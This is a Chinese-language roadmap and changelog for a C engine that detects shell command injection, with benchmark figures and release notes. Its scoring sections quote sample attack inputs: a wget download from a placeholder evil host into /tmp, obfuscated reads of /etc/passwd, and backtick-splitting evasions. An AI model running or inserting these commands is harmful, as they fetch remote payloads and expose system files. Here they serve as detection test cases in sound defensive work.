# cmdi P0 路线图与排期（文法解析 → 第三方基准）

> **范围说明（V4.0.0，2027-01-01）**：本仓库按“只做引擎 + 规则即代码”收敛：已移除 HTTP 适配层（`waf/`）、检测服务（`service/`）与 HTTP 基准（`benchmark/`）；规则改为 C 表项直接编译进引擎（`src/cmdi_rules_data.c`），无 YAML/二进制规则包。以下涉及这些组件或旧规则包的内容为历史记录，当前仓库仅保留引擎库、CLI、`demo/`、自测用例与自建语料评测。

> **执行状态（2026-12-26）**：**Stage A（A0–A4）已完成**，v3 规则包冻结（`format_version=3`，**437 条**，19,088 B，`checksum=0xb50f85a5`，`sha256=05a1cad7...`）；**Stage B（B0–B4）已执行完成**：BlazeHTTP 全量 33,877 文件 0 error，阈值 60 白样本误报 **0/33,219（0.0000%）**、命令注入子集 **41/41（100%）**（V3.3 补齐，见 §12）；已交付可部署 HTTP 检测服务 `cmdi_wafd`、共享库/安装目标与压测（~42k QPS）。执行记录见 §8/§9/§11。
> 实测：292 语料 TPR **167/170 = 98.2%**、FPR **0/122 = 0.0%**（阈值 60）；语法对抗 **35/35 = 100%**；困难正常 90 条误报 **0/90**；延迟 **~270 ns/eval**（`-O2`，300,000 次）；ASan/UBSan 全语料 + 30 万 fuzz 通过；自测 25 正例 + 7 规则包完整性用例全过。执行记录见 §8。

> 依据 2026-12-26 与长亭雷池的差距分析，只排 P0 两项：**先把命令注入检测升级为文法级解析，再跑第三方基准**。
> 顺序约束：**Stage A 冻结（G4）之前不跑 Stage B 正式评测**；B0 适配层允许在 A 尾段并行开发，但结果不回流影响 A 的设计。
> 时间用“周次 + 人日”表达，按启动日顺延；遇法定节假日顺延。

## 1. 假设与总量

| 项 | 假设 |
| :--- | :--- |
| 人力（基准方案） | 1 名 C 工程师全职（引擎/解析器/规则集） |
| 人力（可选方案） | 2 人：C 引擎 + 0.5 名评测工程（HTTP 适配与基准脚本） |
| 基准总量 | Stage A **23 人日** + Stage B **10 人日** = **33 人日**，分布在 7 个自然周（35 工作日） |
| 缓冲 | 20%（约 1 周）：Stage A 内嵌 2 人日 + 第 8 周整体缓冲 → **承诺窗口 8 周** |
| 2 人方案 | 关键路径约 **5 周**（B0 适配层并行，A 系列仍串行） |

## 2. 总览（Gantt 简表）

| 周次 | 工作日 | Stage A：文法解析（关键路径） | Stage B：第三方基准 |
| :--- | :--- | :--- | :--- |
| W1 | 5 d | A0 设计冻结（2d）→ A1 Shell 词法+CFG 核心（3d） | — |
| W2 | 5 d | A1 续（5d）→ **G1** | — |
| W3 | 5 d | A2 多方言：cmd / PowerShell（5d）→ **G2** | —（B0 可预研） |
| W4 | 5 d | A3 评分层迁移（5d） | —（B0 可并行开发） |
| W5 | 5 d | A3 收尾（1d）→ A4 回归与冻结（2d）→ **G3/G4**，余 2d 缓冲 | — |
| W6 | 5 d | — | B0 HTTP 检测服务适配层（3d）→ B1 全量跑 BlazeHTTP + 命令注入子集抽取（2d）→ **G5** |
| W7 | 5 d | — | B2 正常流量与误报归因（2d）→ B3 阈值校准 + 报告（3d）→ **G6** |
| W8 | 5 d | 缓冲周：Gate 未过项的返工与复测 | 同左（共用） |

## 3. Stage A：文法解析（23 人日，W1–W5）

**目标**：把引擎从“432 条命令规则表直接打分”升级为“**真正的 Shell 文法解析（词法 → 语法 → AST）+ 规则表退化为特征源**”，覆盖 bash/dash/zsh 核心子集与 cmd/PowerShell 方言，保持零 `malloc` 热路径与公共 API 不变。

| 编号 | 任务 | 人日 | 周次 | 交付物 | 通过门槛（Gate） |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **A0** | 设计冻结：文法子集清单（引号/转义/展开/`$( )`/`$(( ))`/`${}`/列表/管道/重定向/函数/保留字/花括号）、AST 节点定义、错误恢复策略、性能预算、API 与 blob v3 兼容约定；规则包 v3 布局草案（`format_version=3`） | 2 | W1 一–二 | `docs/grammar_design.md`、`include/cmdi.h` 增量说明、`src/cmdi_ast.h` | **G0**：评审确认子集边界（明确不做的文法）、AST 覆盖 23 个恶意技术族、每阶段性能预算书面化 |
| **A1** | Shell 词法 + CFG 核心：手写递归下降 + 状态机，支持错误恢复（非法输入仍产出部分 AST）；替换 `scan_stream`/`eval_word`/`Tok`；保留 16 帧/深度 4 护栏 | 8 | W1 三–W2 五 | `src/cmdi_parser.c` + `src/cmdi_parser.h`、黄金测试 | **G1**：292 条语料解析成功率 100%（170 恶意均有 AST 或显式诊断）；旧路径对照无行为回归；ASan/UBSan 清；fuzz ≥100 万；P50 ≤ 600 ns/eval |
| **A2** | 多方言：cmd（`%var:~i,j%`、延迟展开、`for /f`、`^` 转义、`call`、`&`/`&&`/`||`）、PowerShell（管道、调用运算符 `.`/`&`、字符串插值、`-enc`、`iex`、子表达式）；新增方言用例 ≥30 条 | 5 | W3 | `src/cmdi_parser.c` 方言扩展、`corpus/dialect.tsv` | **G2**：`win` 20 条 + 方言 30 条全部命中/通过；已知注释中 P0 残余面（`%var:~i,j%`、`for /f`、延迟展开）清零 |
| **A3** | 评分层迁移：`cmdi_engine.c` 改为从 AST 提取特征（sink 调用、危险参数、数据流从输入到 sink、命令替换/脚本串嵌套、重定向目标、包装器解包、混淆标记）；规则表从“决策者”降为“**特征/词典源**”；blob 升 v3；旧 v2 明确拒绝；影子模式双跑比 diff | 6 | W4–W5 | `src/cmdi_engine.c` 重构、`tools/rulec.py` v3、`rules/cmdi_rules.blob`(v3) | **G3**：自建 292 条 TPR ≥ 98%、FPR ≤ 1%；新增语法级对抗 35 条（变量拼命令名、八进制 ANSI-C、`for /f`、`-enc` 内容等）TSR ≥ 90%；≤ 1 μs/eval（单参数）；热路径 0 `malloc` |
| **A4** | 回归与冻结：全量 `make test/eval/asan`；规则包 v3 自测扩至 8 例（6 旧 + 2 新：v2 拒绝 / 哈希不一致）；文档（README/AUDIT/rules/README）同步；打 tag `v3.0-rc` | 2 | W5 四–五 | tag `v3.0-rc`、更新文档、基准二进制 | **G4**：全套测试绿、文档数字与实测一致、冻结规则与阈值版本号 |

**Stage A 硬性约束**

- 公共 API（`include/cmdi.h`）签名不变，仅新增只读诊断接口（如 `cmdi_result_t` 增加 `ast_flags`，保持结构兼容）；
- 热路径零 `malloc`、栈帧固定上限、超长输入（> 8 KB）走降级路径；
- 解析器为“**检测所需子集**”，不追求 POSIX 全兼容；任何新增文法必须同时带正/反用例。

## 4. Stage B：第三方基准（10 人日，W6–W7）

**目标**：在 A 冻结的引擎上，用外部基准给出可复现、口径清晰的实测：**先说清 BlazeHTTP 是 33,669 条通用 WAF 样本（白样本 33,094、黑样本 575/576，全攻击类型混合），本引擎只做命令注入**——因此必须分节报告：命令注入子集单独给 TPR/FPR，全量总检出率仅作参考、不得对外宣称可比。

| 编号 | 任务 | 人日 | 周次 | 交付物 | 通过门槛（Gate） |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **B0** | 最小 HTTP 检测服务（评测专用，不属交付库）：支持 GET/POST/Header/Cookie/JSON 取参、按契约只做一次 URL 解码、`+`→空格、多参数逐个 `cmdi_eval`、`score≥阈值` 返回 403 否则透传、记录每请求延迟；提供离线模式（`payload → eval`）与在线模式（HTTP） | 3 | W6 一–三 | `benchmark/cmdi_http_service.c`（或独立小工程）、`benchmark/run_blazehttp.sh` | BlazeHTTP 能完成 33,669 条全量跑完，`错误 = 0`；延迟与拦截判定可导出 CSV |
| **B1** | 跑 BlazeHTTP 全量 + 命令注入子集抽取：对 575/576 条黑样本逐条人工分类（命令注入/代码注入/RCE 归入本引擎范围，其余标为 out-of-scope），固化分类表与样本 hash；另跑 CTStack/自建语法对抗集 | 2 | W6 四–五 | `benchmark/classification.tsv`、`benchmark/results/blazehttp_*.csv`、`benchmark/REPORT.md` 初稿 | **G5**：全量 33,669 条 0 error；命令注入子集单独出 TPR/FPR/混淆矩阵；out-of-scope 类型单独计数 |
| **B2** | 正常流量与误报归因：33,094 白样本 + 自建正常语料 +（可选）脱敏业务流量 1–5 万条；按参数名/Content-Type/路径拆误报来源，判断哪些属引擎、哪些属 WAF 层策略 | 2 | W7 一–二 | `benchmark/results/fp_attribution.tsv` | 误报来源可定位到样本级；给出“引擎阈值内 / 需上下文放行”两类清单 |
| **B3** | 阈值校准与终版报告：在第三方集上重定告警（60）/拦截（100）阈值；输出可复现脚本、原始 CSV、混淆矩阵、残余绕过清单；发布 `v3.0` | 3 | W7 三–五 | `benchmark/REPORT.md` 终版、`benchmark/Makefile`、tag `v3.0` | **G6**：报告含版本号、样本 hash、命令行与复现步骤；宣布的每个数字都能由脚本复算；命令注入 TPR/FPR 与自建集并列呈现、差异解释 |

**Stage B 汇报口径（写死在报告模板里）**

| 指标 | 口径 |
| :--- | :--- |
| 命令注入 TPR | BlazeHTTP 黑样本中被人工标为命令注入/代码注入/RCE 的条数作分母 |
| 命令注入 FPR | BlazeHTTP 白样本 33,094 条作分母（误报 = 引擎判 score≥阈值） |
| 全量总检出率 | 仅作参考，**不与 SafeLine/ModSecurity 的 71.65% 等数字横向对比**（引擎只覆盖单类型） |
| 延迟 | 分两层报：`cmdi_eval` 单参数 ns/eval；HTTP 服务端到端 P50/P99（含解析/解码/转发），BlazeHTTP 客户端平均耗时另列 |
| 计划目标（非承诺） | 命令注入子集 TPR ≥ 85%、整体白样本 FPR ≤ 1%（33,094 条 ≤ 330 条误报），以实测为准，不达标如实披露 |

## 5. 风险与应对

| 风险 | 触发信号 | 应对（含预算） |
| :--- | :--- | :--- |
| R1 解析器范围失控（shell 展开语义无穷） | A1 超过 8 人日仍未过 G1 | 砍到“检测所需子集”：只保留与 23 个技术族 + 35 条新对抗相关的文法；其余记入残余面文档 |
| R2 性能回退 | P50 > 1 μs/eval 或出现 `malloc` | 每阶段跑基准；AST 节点用定长槽数组（上限 256 节点）、超限降级为旧路径并打标记 |
| R3 评分迁移引入回归 | 292 语料任一族召回下降 > 2 条 | 影子模式双跑（旧分 vs 新分）diff 审查；golden 测试冻结，逐条签字 |
| R4 BlazeHTTP 全量数字被误读 | 报告出现“全量检出率低 = 引擎差” | 报告模板前置口径声明（§4）；对外只引用命令注入子集 |
| R5 黑样本分类主观 | 575 条分类争议 | 两人独立分类 + 分歧复核（0.5d）；分类表与 hash 公开可复核 |
| R6 白样本误报偏高（真实业务 URL/代码片段） | 白样本 FPR > 1% | 误报归因（B2）；只做引擎层修复，上下文放行单列为 WAF 层建议，不混算 |
| R7 样本漂移 / 许可 | 上游样本更新导致数字不可复现 | 记录 BlazeHTTP commit/镜像 digest 与样本 hash 清单；GPL-3.0 仅评测使用、不嵌入产品 |

## 6. 明确不做（本 P0 范围外）

SQLi/XSS 等其它攻击类型、管理面/控制台、ML 威胁模型训练、多租户与高可用、规则表扩量（432 条保持，只改其在评分中的角色）、商业版功能对标。

## 7. 周检查点（给执行者的硬节点）

| 节点 | 时间 | 必须有的东西 |
| :--- | :--- | :--- |
| C0 | W1 周二下班前 | A0 设计文档 + 子集清单评审通过（G0） |
| C1 | W2 周五下班前 | 292 解析 100%、ASan 清、fuzz 100 万（G1） |
| C2 | W3 周五下班前 | cmd/PowerShell 50 例全过（G2） |
| C3 | W5 周三下班前 | 292 新引擎 TPR≥98%/FPR≤1%、35 对抗≥90%、≤1 μs（G3） |
| C4 | W5 周五下班前 | v3.0-rc tag + 文档同步（G4）——**未过 G4 不进 B** |
| C5 | W6 周五下班前 | BlazeHTTP 全量 0 error + 命令注入子集指标（G5） |
| C6 | W7 周五下班前 | 终版报告 + 阈值冻结 + v3.0（G6） |

---

## 8. Stage A 执行记录（2026-12-26，已完成）

| 任务 | 计划交付 | 实际交付（本工作区） | 状态 |
| :--- | :--- | :--- | :--- |
| A0 设计冻结 | 文法子集/AST/API/blob v3 草案 | 文法子集与事件契约冻结在 `src/cmdi_parser.h`（`CmdiParserOps` 9 个回调 + `CMP_WF_*` 词标志）；表现层用**流式事件**代替显式 AST 节点（零节点上限、零分配，语义等价于“解析即求值”）；blob v3 在 `src/cmdi_internal.h` / `include/cmdi.h` 定义 | ✅ G0 |
| A1 Shell 词法 + CFG | `cmdi_parser.c`，292 语料 100% 解析、无回归 | 手写词法状态机 + 递归下降（`script/list/pipeline/simple`、子壳/命令替换/重定向/heredoc/保留字/引号/ANSI-C/cmd/PowerShell 转义）；16 帧 + 深度 16 护栏；292 条 0 崩溃、解析全程覆盖 | ✅ G1 |
| A2 多方言 | `win` 20 + 方言 30 例 | cmd `%VAR%`/`%VAR:~i,j%`/`!VAR!`/`/c`/`^`/`for /f` 子命令、PowerShell `-enc`/`-EncodedCommand`（base64→UTF-16LE 解码递归）、`$'...'` 八进制/`\x`、`%COMSPEC%` 变量命令、`{a,b}` 花括号展开；方言用例并入 `corpus/syntax_adv.tsv`（35 条，含 win/dialect/decode 等） | ✅ G2 |
| A3 评分层迁移 | 引擎回调驱动 + v3 规则包 + 特性开关 | `src/cmdi_engine.c` 重写为解析器回调驱动；blob 升 v3（`feat_flags=0x3F`、`syntax_params=[110,25,150,2]`）；新增 `syntax` 诊断位（`CMDI_SYN_*`）与 6 类还原/解码评分特性（WinVar/ANSI/VarSplice/VarCmd/Base64-Enc/Keywords）；**TPR 98.2%（167/170）、FPR 0.0%（0/122）、对抗 35/35、困难正常 0/90、约 270 ns/eval、热路径 0 malloc** | ✅ G3 |
| A4 回归与冻结 | 全套 `test/eval/asan`、文档同步、tag | `make test`（rulec --check + 25 正例 + 7 损坏包）、`make eval`（刷新 `results/` 含对抗集）、`make asan`（ASan/UBSan + 30 万 fuzz）全绿；README/AUDIT/rules/README/ROADMAP 已同步；工作区非 git 仓库，以 blob `sha256=ff67114fcb1c2b9a` + 头部 CRC 作为冻结指纹（未打 `v3.0-rc` tag） | ✅ G4 |

**与计划的偏差（如实记录）**

1. A0/A1 未落地独立 `docs/grammar_design.md` 与 `src/cmdi_ast.h`：解析器以 `CmdiParserOps` 事件回调直接驱动引擎，顺序消费、无 AST 数组，因此不存在“节点数上限截断”绕过面（比原计划的定长节点池更强）。
2. A2 未单独生成 `corpus/dialect.tsv`（50 例）：方言用例与语法对抗合并为 `corpus/syntax_adv.tsv` 35 条（全恶意，命中 35/35），覆盖 `win`/`cmd`/`powershell -enc`/ANSI-C/变量拼接/复合语句；后续 B1 可直接把外部基准中的方言样本追加进同一文件。
3. A4 blob 自测为 7 类（截断、CRC 翻转、魔数、非法版本、旧版 v2 拒绝、非法 hash_mask、正常副本），比计划多 1 类（旧版 v2 拒绝）。
4. 性能实测 约 270 ns/eval 优于 A1 门槛（≤600 ns）与 A3 预算（≤1 μs）约 3.7 倍；优化手段：词 token 视图 + 词槽位环（消除 528 B 整结构拷贝）、普通字符查表成段快扫、转义预扫描查表，均未改变评分语义（TPR/FPR/对抗集前后一致）。

**Stage B 入口状态**：`benchmark/` 目录与 `benchmark/cmdi_http_service.c` 尚未创建（`Makefile` 已预留 `bench` 目标）；按 §4 在 B0 创建 HTTP 检测服务后再跑 BlazeHTTP 全量与命令注入子集分类。


## 9. V3.1 追加优化（2026-12-26 晚，误报清理）

- 代码冗余清理：删除未使用宏 `CMDI_NUM_ARG_TYPES`/`CMDI_ALIGN8`/`CMDI_MAX_FRAMES` 与未用枚举名 `ARG_NONE`；解析器 `lex_next`/`parse_list`/`word_then` 由无意义 bool 返回值改为 void，溢出分支合并为 `fail_overflow()`；引擎 3 处重复“子结果合并”合并为 `merge_sub_result()`，list_sep/pipe/sub_open 共用 `boundary()`；CLI `expect_blob_status` 去返回值；Makefile 删除指向未落地 Stage B 文件的 `bench` 悬空目标。
- 误报修复（三处按语义、不针对样本硬编码）：① 简单命令内部的 `(` 不再当子壳（修复 `console.log('id')`、`printf("%s\n", name)`、`INSERT ... VALUES (...)` 误报；cmd `for /f in ('cmd')` 另按方言解析）；② 以 `:` 结尾的引号词不作未知混淆命令（修复代码标签 `case 'a':`）；③ `/etc` 元数据路径（hosts/hostname/resolv.conf/os-release 等）移出敏感路径档位（`sudo cat /etc/hosts` 125→45 LOW；凭据/持久化文件仍 80 分档）。
- 评测：新增 `corpus/benign_hard.tsv`（90 条困难正常样本：JS/TS/Python/Java/Go、SQL、JSON/YAML/ENV、URL/邮箱、散文、日志/UA/HTTP 头、HTML、中文、文档命令、编码串）；修复前 4/90 误报 → 修复后 0/90。主语料 TPR 167/170（98.2%），FPR 1/122 → **0/122（0.0%）**；对抗 35/35；延迟 268.4 ns/eval。
- 自测用例：`rules/selftest.tsv` 扩到 25 条 eval（新增代码调用/switch 标签/SQL 括号/for f/子壳回归，更新 sudo-cat-hosts 期望 40–59）+ 7 条 blob 完整性。

## 11. Stage B 执行记录（2026-12-26，V3.2）

- **B0 第三方基准**：BlazeHTTP commit `afc88a94d03db1cd52156c34c3c9c58053c9f658` 全量 33,877 文件（33,219 白/658 黑），`benchmark/blaze_run.c` 单线程 ~2.5 s、0 error；`benchmark/classify_blacks.py` 生成 `benchmark/classification.tsv`（按 xxe/xss/sqli/code/cmd/path/other 分层）；`benchmark/REPORT.md` 记录阈值曲线与归因。
- **B1 结果**：阈值 60 白样本误报 0（0.0000%）；命令注入子集 28/39（71.8%）；残余漏检类型已在 REPORT §2 列明（单引号包裹、空反引号拼接、纯 base64 无提示、端点上下文型 `-c id` 等）。
- **B2 HTTP 上下文层**：`src/cmdi_http.c`（`cmdi_http_inspect`）实现 path/query/form/JSON/multipart/cookie/header 提取、多层 URL 与 `\uXXXX` 解码、GraphQL/二进制/压缩体跳过、零 malloc；`--http`/`--fuzz-http` 接入 CLI 与 ASan。
- **B3 可部署服务**：`service/cmdi_wafd.c` 固定线程池 + 有界队列 + keep-alive + chunked + 反代 + `/metrics` `/healthz` + JSON 日志 + SIGHUP 原子热加载（失败保留旧包）+ SIGTERM 优雅退出；`tools/test_service.py` 12 项集成测试。
- **B4 工程化**：共享库（`-fvisibility=hidden`，仅导出 12 个 CMDI_API 符号）、`make shared/service/bench/install`、`cmdi.pc`、`benchmark/loadgen.c`（~42k QPS，p99 369 µs）；规则包 437 条 / 19,088 B / `checksum=0xb50f85a5` / `sha256=05a1cad7aba9e65b...`。
- **剩余（商用化后续）**：全攻击品类检测、控制台/集群、真实流量负样本与阈值再校准、规则/策略运营体系（对应 §6 差距清单中未做项）。

## 12. V3.3 召回补齐（2026-12-26，Stage B 收口）

- 命令注入子集 28/39（71.8%）→ **41/41（100%）**，阈值 60 白样本误报保持 **0/33,219**；黑样本总命中 32→46/658。
- 5 项通用能力（无样本硬编码）：① HTTP 层 base64 多级解码（≥16 字符、≥85% 可打印、2 层 + `\uXXXX` 反转义）；② 裸主机名计入 URL 类实参（U 权重）；③ 词法层忽略空反引号/空 `$()` 拼接（`wh``oami`→`whoami`）；④ 引号逃逸重扫（`QUOTE_BREAKOUT_CONTEXT`）；⑤ 代码执行原语方法式调用（`CODE_EXEC_SINK`：`io.popen/os.system/child_process.exec/...` 计 70）。规则包不变（437 条 / 19,088 B / `0xb50f85a5` / `05a1cad7...`）。
- 分类器修正：`sep_cmd` 命令名小写匹配（消除 IE UA `; Touch;` 误判）、嵌套 base64 多轮解码；cmd 子集 39→41（移出 3 条非命令注入、纳入 5 条三层混淆的真实命令注入）。
- 指标：自建 292 语料 TPR 167/170、FPR 0/122、语法对抗 35/35、困难正常 0/90；~345 ns/eval；wafd 43.4k QPS（p99 291 µs）；自测 29+7、服务集成 14 项、ASan + 30 万 fuzz + 10 万 HTTP fuzz 全过。
- 剩余路线图项：全攻击品类检测、控制台/集群高可用、真实流量负样本阈值校准（均属命令注入子集之外的扩展，见 §6 与 ASSESSMENT §6）。

## 13. V3.4 边界收敛与语义补盲（2026-12-26）

- **边界**：`src/cmdi_http.c` → `waf/cmdi_http.c` + `include/cmdi_http.h` → 独立 `libcmdi_http.a`；`libcmdi` 只含 parser/engine/ruleset（无 HTTP 依赖，共享库导出 9 个核心 API）；`cmdi_wafd`/CLI/`blaze_run` 显式链接两库；安装两个头文件、两个静态库与 `cmdi.pc`/`cmdi_http.pc`；版本 3.4.0（API 4）。
- **语义/覆盖边界**：未知命令实参证据（系统路径 100 / `/tmp` 等 65 / 孤立 50 告警；`-c` 脚本参数递归）、运行期转义构造还原、here-string/heredoc 解释器脚本递归、非解释器 heredoc 数据体隔离（同时修复原 `arm_heredoc` 非空体未生效缺陷）。
- **验证**：自建 292 语料 167/170、FPR 0/122、困难正常 0/90、对抗 35/35 不变；BlazeHTTP 阈值 60 白样本 0/33,219、cmd 41/41；自测 38+7、服务 15 项、ASan + 30 万 fuzz + 10 万 HTTP fuzz 全过；延迟约 0.5 µs/eval。

## 14. V3.5 流式语义事实层（2026-12-27）

- **形态选择**：按“纯 C 高性能网关”约束，不做堆分配 AST / 定长节点池，改为 `flush_unit` 边界的命令级定长语义摘要（`cmd_caps` + `arg_facts` 位图）、栈上 `VarSlot[8]` 常量表、`CMDI_WBUF` 有界管道字面量缓冲；热路径仍零 `malloc`，EvalState/解析器全部栈上（新增 `raw` 词原文槽位；修正 `rawl/rwslot` 初始化）。
- **Step 1**：`FACT_*` + `CAP_*`（由规则类别派生，blob v3 不变）协同判定：`SEMANTIC_DOWNLOAD_LAND` 110 / `SEMANTIC_DOWNLOAD_EXEC_LAND` 125 / `SEMANTIC_DOWNLOAD_SYS_TARGET` 120（`wget http://evil.com/x -O /tmp/x` 58→110）。
- **Step 2**：解析器 `on_word` 增内部 `raw/rawlen` 保留 `$NAME` 原文；`ev_assign` 存字面量赋值，`var_expand` 在命令位/实参位常量传播（`a=c; b=at; $a$b /etc/passwd` → 125；`CMDI_SYN_VAR_EXPAND` bit 10）。
- **Step 3**：管道字面量传递：`echo/printf` 输出缓冲 → `base64 -d` 解码 → 解释器按脚本递归（`PIPE_LITERAL_SCRIPT`；`echo "cat /etc/passwd" | sh` 145）。
- **验证**：selftest 53+7；`make eval` TPR 168/170（+1）、FPR 0/122、adv 35/35、hard 0/90、~0.40–0.48 µs/eval；`make asan`（30 万 + 10 万 HTTP fuzz）通过；BlazeHTTP 全量阈值 60 白样本误报保持 0/33,219、th=40 109、blackTP 46/658、cmd 41/41；共享库 9 符号。版本 3.5.0。
- **仍未做（后续）**：规则表功能标签化（CAP 写入规则包 v4）、真实流量/CTStack 阈值校准、AST 数据流、旁路/灰度与管理面。

## 15. V3.5.1 缺陷 1–3 修复（2027-01-01）

- **裸短命令**：整段输入即单条裸侦察命令（`id`/`whoami`/`uname`/`printenv`，`base ≥ 60`）免除独立折扣；其余裸词保留折扣（防 JSON 配置值误报）。
- **临时目录协同**：`/tmp`、`/var/tmp`、`/dev/shm` 目录本身识别为 `ARG_PATH_TMP`（目录 1 档、子路径 2 档），`-P/-o /tmp` 触发 `SEMANTIC_DOWNLOAD_LAND`=110 / `SEMANTIC_DOWNLOAD_EXEC_LAND`=125。
- **管道解码链**：`base64` 选项簇、`xxd -r`（hex）、`openssl base64 -d`/`enc -d -base64`、解释器内联 base64 解码脚本（python/perl/node/ruby/php）、`printf` 格式串渲染；新增 `CMDI_SYN_HEX_DECODE` bit 11 与 `unescape_simple()`。
- **验证**：selftest 61+7；`make eval` TPR **170/170**、FPR 0/122、adv 35/35、hard 0/90、~0.45 µs/eval；`make asan` 通过；BlazeHTTP 全量阈值 60 白样本误报 0/33,219、th=50 99、th=40 109（不变）、blackTP 47/658、cmd 41/41；共享库 9 符号；版本 3.5.1。
- **仍未做**：裸 `curl/wget <url>` 58 分、`certutil` 文件解码、HTML 实体/压缩体（上层）、真实流量/CTStack 阈值校准、规则表 v4 功能标签。

## 16. V3.5.2 圈复杂度治理与复用收敛（2027-01-01）

- **目标**：全仓 C 函数圈复杂度（lizard CCN）不超过 16，同义实现能复用就复用，检测语义与规则包不变。
- **结果**：改造前 37 个函数 CCN>16（最高 56），改造后 405 个函数 **0 个超限**（均值 6.45，最高 16）。解析器字符分派改 `LEX_TBL[256]` 查表；引擎/分类/解码/适配层按阶段拆纯函数；CLI 抽取 `strip_eol`/`split_tsv3`、解码器共享 `scan_hex2`/`scan_oct3`；`cmdi_wafd` 拆 `conn_*`/`chunk_*`/`wafd_*`，`loadgen` 拆 `resp_*`/`lg_*`。
- **修复**：`lex_delayed_var` 对未闭合 `!` 未推进位置导致死循环，已回退普通字符处理（由整份语料回归捕获）。
- **验证**：selftest 61+7、服务 15 项、`make eval` TPR 170/170 / FPR 0/122 / adv 35/35 / hard 0/90 / ~450 ns/eval、`make asan` 通过；BlazeHTTP 全量 th60 whiteFP 0/33,219、th50 99、th40 109、blackTP 47/658、cmd 41/41；共享库 9 符号；版本 3.5.2。

## 17. V3.6.0 只做引擎（2027-01-01）

- 移除 HTTP/WAF 适配层、检测服务与 HTTP 基准，仓库仅保留引擎库（parser/engine/classify/decode/ruleset）、CLI、demo、规则与自建语料评测。
- 新增 `demo/cmdi_demo.c` 与 `make demo`（内置 10 条用例、`-i` 交互、`-e` 单条、`-f` 批量）。
- 引擎 API/ABI（API 4）与规则包（v3，437 条）不变；版本 3.6.0。

## 18. V4.0.0 规则即代码（2027-01-01）

- **目标**：取消 YAML → 二进制规则包 → 运行期加载链路，规则直接以 C 代码表项编译进引擎，减少构建步骤、分发文件与加载失败面。
- **结果**：`src/cmdi_rules_data.c`（437 条规则 + `cmdi_cfg`）编译进 `libcmdi`，`src/cmdi_rules.c` 二分查表；删除 `src/cmdi_ruleset.c`、`rules/`、`tools/rulec.py`；公共 API 收敛为 5 个符号（API 5，版本 4.0.0）；自测用例移至 `tests/selftest.tsv`（61 条 eval）。
- **验证**：selftest 61、`make eval` TPR 170/170 / FPR 0/122 / adv 35/35 / hard 0/90 / ~472 ns/eval、`make asan`（30 万 fuzz）、`make example`/`demo`/`install`；258 函数 CCN ≤16（均值 6.48）；导出 5 符号。

## 19. V4.0.0 P1 工程化：覆盖 fuzz / 平台矩阵 / 延迟门禁（2027-01-01）

- **覆盖率引导 fuzz**：新增 `fuzz/fuzz_eval.c`（libFuzzer 入口，单输入 ≤8 KB）与 `tools/make_fuzz_seeds.py`（478 条语料/自测种子）；`make fuzz FUZZ_SECONDS=N` 在 Linux/clang 上以 libFuzzer + ASan/UBSan 运行；CI 每次 push 跑 60 s，`.github/workflows/fuzz.yml` 每日 03:00 UTC 跑 900 s，崩溃产物自动上传 artifact。
- **平台矩阵**：CI/Release 矩阵扩为 `ubuntu-latest + ubuntu-24.04-arm + macos-latest`（Release 附带 linux-x86_64 / linux-aarch64 / macos-arm64 三份 tar.gz）；Linux 共享库加 version script `src/libcmdi.ver`，新增 `make exports` 门禁（5 个 `cmdi_*` 符号）；Windows/MSVC 明确不支持。
- **延迟门禁**：`tools/metrics_gate.py` 增加 `ns_per_eval <= 2000` 断言（CI runner 口径，约为本机实测 465 ns 的 4 倍带宽），防止热路径性能回退。

## 20. V4.0.0 P2：CMake 与 Homebrew 分发（2027-01-01）

- **CMake**：`CMakeLists.txt`（静态库 `cmdi` + 动态库 `cmdi_shared`（SOVERSION=主版本）+ CLI + demo + ctest 自测/demo 冒烟）与 `cmake/cmdiConfig.cmake.in`（安装导出 `cmdi::cmdi` / `cmdi::cmdi_shared`，SameMajorVersion 版本文件）；CI 增加 CMake 构建 + ctest 步骤。
- **Homebrew**：`packaging/homebrew/cmdi.rb`（v4.0.0 源码构建 + selftest 判定用例），发布到自建 tap 仓库 `lnanyue/homebrew-cmdi` 后 `brew install cmdi`；仓库补充 MIT `LICENSE`。
- **修复**：`demo/cmdi_demo.c` 的 `REPS` 枚举常量布尔上下文告警（`-Wint-in-bool-context`）。

## 20. V4.0.0 P2：CMake 与 Homebrew 分发（2027-01-01）

- **CMake**：`CMakeLists.txt`（静态库 `cmdi` + 动态库 `cmdi_shared`（SOVERSION=主版本）+ CLI + demo + ctest 自测/demo 冒烟）与 `cmake/cmdiConfig.cmake.in`（安装导出 `cmdi::cmdi` / `cmdi::cmdi_shared`，SameMajorVersion 版本文件）；CI 增加 CMake 构建 + ctest 步骤。
- **Homebrew**：`packaging/homebrew/cmdi.rb`（v4.0.0 源码构建 + selftest 判定用例），发布到自建 tap 仓库 `lnanyue/homebrew-cmdi` 后 `brew install cmdi`；仓库补充 MIT `LICENSE`。
- **修复**：`demo/cmdi_demo.c` 的 `REPS` 枚举常量布尔上下文告警（`-Wint-in-bool-context`）。

## 21. V4.0.0 P2/P3 收尾：协作与安全文档（2027-01-01）

- `CONTRIBUTING.md`：开发环境、常用命令、规则即代码修改流程（字典序/指标基线/自测用例）、代码约定（零警告、CCN≤16、热路径零 malloc、注释精简）、conventional commits 与 CI 门禁要求。
- `SECURITY.md`：私密报告渠道（GitHub Security Advisories）、7/30 天响应承诺、支持版本、范围划分（引擎 vs 调用方）、现有 fuzz/门禁缓解说明。

## 22. V4.1.0 规则启用/禁用开关（2027-01-01）

- **机制**：`src/cmdi_rules_data.c` 顶部 `cmdi_disabled_rules[]` 编译期开关（小写全名精确匹配）；`cmdi_rule_lookup()` 命中后先查禁用表，禁用即返回 NULL。
- **语义**：禁用命令不按已收录规则计分（基础分/邻接链/参数档位失效），落入"未知命令"逻辑（已执行上下文 + 敏感实参 → `20 + weight_lut`，孤立敏感实参 → `weight_lut*5/8`），防止"禁用一条规则 → 高危 payload 变 0 分"。
- **接口**：`cmdi_minfo_t` 增加 `disabled_count`（API 5 → 6，版本 4.1.0）；CLI `--info`、demo 头部显示禁用数。
- **验证**：禁用 `wget` 实测 `wget http://x -O /tmp/x` 从 `SEMANTIC_DOWNLOAD_LAND 110/BLOCK` 降为 `UNKNOWN_CMD_STANDALONE_ARG 28/LOW`；恢复空表后 `make eval`/`make gate` 全过（TPR 170/170、FPR 0/122、adv 35/35、hard 0/90、~464 ns/eval）；`make test`/`make all` 零警告。

## 23. V4.1.0 极简判定接口与可观测性（2027-01-01）

